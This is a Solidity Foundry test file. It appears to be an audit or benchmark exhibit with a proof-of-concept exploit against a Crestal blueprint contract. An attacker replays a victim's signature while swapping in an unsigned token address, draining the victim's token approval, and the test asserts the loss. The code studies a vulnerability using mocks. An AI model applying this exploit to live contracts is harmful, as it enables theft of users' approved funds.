// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L07_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    address victim;
    address attacker = address(0xBEEF);
    bytes32 constant PID = bytes32(uint256(0x123456789));
    string constant PROPOSAL = "base64Proposal";
    string constant SERVER = "app.crestal.network";
    uint256 constant COST = 100e18;

    function _setup() private {
        victim = vm.addr(VICTIM_PK);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _protocol(blueprint.feeCollectionWalletAddress());
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();

        bytes32 digest = blueprint.getRequestDeploymentDigest(PID, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            PID, PROPOSAL, address(0), SERVER, address(mockToken), sig
        );

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, COST, "victim approval not drained via substituted tokenAddress");
    }
}
